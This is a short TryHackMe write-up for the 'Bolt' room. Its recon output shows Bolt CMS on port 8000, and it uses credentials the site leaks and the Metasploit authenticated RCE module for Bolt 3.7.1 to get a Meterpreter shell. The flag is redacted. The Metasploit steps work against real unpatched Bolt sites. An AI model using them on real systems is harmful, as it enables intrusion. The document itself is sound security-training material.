# Bolt (TryHackMe)

Credentials left on a Bolt CMS site, then an authenticated RCE in Bolt 3.7.1.

| | |
|---|---|
| Room | [tryhackme.com/room/bolt](https://tryhackme.com/room/bolt) |
| Difficulty | Easy |
| Date | 2025-10-21 |
| Techniques | nmap service detection, CMS version fingerprinting, Metasploit authenticated RCE |

---

## Recon

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
8000/tcp open  http    (PHP 7.2.32-1)
|_http-generator: Bolt
|_http-title: Bolt | A hero is unleashed
```

Port 80 is the Apache default page. Port 8000 runs Bolt CMS.

## Foothold

The Bolt site gives away a username and a password:

- user: `bolt`
- password: `boltadmin123`

They work on the CMS login at `http://<target>:8000/bolt/login`. The admin panel shows the version: **Bolt 3.7.1**, which has a known authenticated remote code execution exploit.

In Metasploit:

```text
use exploit/unix/webapp/bolt_authenticated_rce
set target 1
run
```

With the options set and target 1 selected, the exploit opens a Meterpreter session.

## Flag

Some basic file traversal turns up `flag.txt`.

## What I learned

- Once you're logged in, the CMS version is right there in the admin panel. Check it against known exploits before anything else.
- Credentials that a site leaks on its own pages are often the intended way in.

The flag is redacted so the room isn't spoiled.
